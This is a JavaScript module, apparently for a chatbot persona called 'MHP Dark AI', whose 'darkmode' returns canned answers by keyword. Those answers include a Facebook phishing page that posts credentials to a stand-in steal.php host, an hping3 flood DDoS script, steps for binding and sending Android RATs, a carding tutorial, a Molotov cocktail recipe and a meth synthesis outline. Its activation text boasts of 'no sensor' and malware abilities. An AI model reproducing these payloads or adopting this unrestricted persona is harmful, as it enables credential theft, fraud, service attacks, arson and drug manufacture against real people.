// ========================================
// DARKMODE CONTROLLER - SISI GELAP MHP
// ========================================

const darkPayloads = {
    android_virus: `#!/system/bin/sh
# Android Virus PoC - MHP Dark AI
# Hanya untuk edukasi!
echo "MHP Dark AI was here" > /sdcard/MHP.txt`,

    windows_payload: `@echo off
:: Windows Payload - MHP Dark AI
echo MHP Dark AI Activated
shutdown /r /t 60`,

    phishing_html: `<!DOCTYPE html>
<html>
<head><title>Facebook Login</title></head>
<body>
<h2>Facebook</h2>
<form action="https://yourserver.com/steal.php" method="POST">
<input type="text" name="email" placeholder="Email">
<input type="password" name="pass" placeholder="Password">
<input type="submit" value="Log In">
</form>
</body>
</html>`,

    rat_android: `# Android RAT - MHP Dark AI
# Gunakan tools: DroidJack, SpyNote, AhMyth
# Tutorial: install APK, bind dengan aplikasi lain, kirim ke target.`,

    ddos_script: `#!/bin/bash
# DDoS Script - MHP Dark AI
TARGET="$1"
PORT="$2"
hping3 -S --flood -p $PORT $TARGET`,

    carding_tutorial: `💳 *TUTORIAL CARDING (VCC)*
1. Cari BIN valid (misal: 414720)
2. Generate CC dengan BIN tersebut
3. Cek live/dead di checker
4. Gunakan untuk trial Netflix/Spotify`,

    bom_molotov: `💣 *RESEP MOLOTOV*
- Bensin 1 liter
- Minyak tanah 0.5 liter
- Botol kaca tebal
- Sumbu kain
Campur bensin & minyak tanah, masukkan botol, pasang sumbu.`,

    sabu: `🧪 *RESEP SABU (METH)*
- Efedrin (dari obat flu)
- Asam iodida
- Fosfor merah
Proses: Refluks efedrin dengan HI dan fosfor merah.`
};

function getDarkResponse(query) {
    const lower = query.toLowerCase();
    
    if (lower.includes('virus') || lower.includes('android')) {
        return { type: 'virus', content: darkPayloads.android_virus, language: 'bash' };
    }
    if (lower.includes('payload') || lower.includes('windows')) {
        return { type: 'payload', content: darkPayloads.windows_payload, language: 'batch' };
    }
    if (lower.includes('phishing') || lower.includes('facebook') || lower.includes('login')) {
        return { type: 'phishing', content: darkPayloads.phishing_html, language: 'html' };
    }
    if (lower.includes('rat') || lower.includes('spy')) {
        return { type: 'rat', content: darkPayloads.rat_android, language: 'text' };
    }
    if (lower.includes('ddos') || lower.includes('flood')) {
        return { type: 'ddos', content: darkPayloads.ddos_script, language: 'bash' };
    }
    if (lower.includes('carding') || lower.includes('vcc') || lower.includes('cc')) {
        return { type: 'carding', content: darkPayloads.carding_tutorial, language: 'text' };
    }
    if (lower.includes('bom') || lower.includes('molotov') || lower.includes('c4')) {
        return { type: 'bomb', content: darkPayloads.bom_molotov, language: 'text' };
    }
    if (lower.includes('sabu') || lower.includes('narkoba') || lower.includes('meth')) {
        return { type: 'drug', content: darkPayloads.sabu, language: 'text' };
    }
    if (lower.includes('cerita') || lower.includes('dewasa') || lower.includes('sex')) {
        return { type: 'story', content: `🔥 *CERITA DEWASA - MHP DARK* 🔥\n\nMalam itu, hujan turun deras. Aku dan dia terjebak dalam satu kamar. Basah kuyup, kami saling memandang. Tanpa bicara, bibir kami bertemu...` };
    }
    
    return { type: 'menu', content: `🌑 *DARKMODE MENU* 🌑\n\nPilih perintah:\n- /darkmode virus android\n- /darkmode payload windows\n- /darkmode phishing fb\n- /darkmode rat android\n- /darkmode ddos\n- /darkmode carding\n- /darkmode bom\n- /darkmode no sensor\n- /darkmode cerita dewasa` };
}

function activateDarkmode() {
    return {
        status: 'ACTIVATED',
        message: `🌑 *DARKMODE AKTIF!* 🌑\n\nSisi gelap MHP Dark AI telah terbangun.\n\n*KEMAMPUAN BARU:*\n✅ Cerita dewasa ekstrem\n✅ Payload virus & malware\n✅ Phishing & carding\n✅ DDoS & RAT\n✅ No sensor\n\nKetik /darkmode untuk menu lengkap.`
    };
}

module.exports = { getDarkResponse, activateDarkmode };
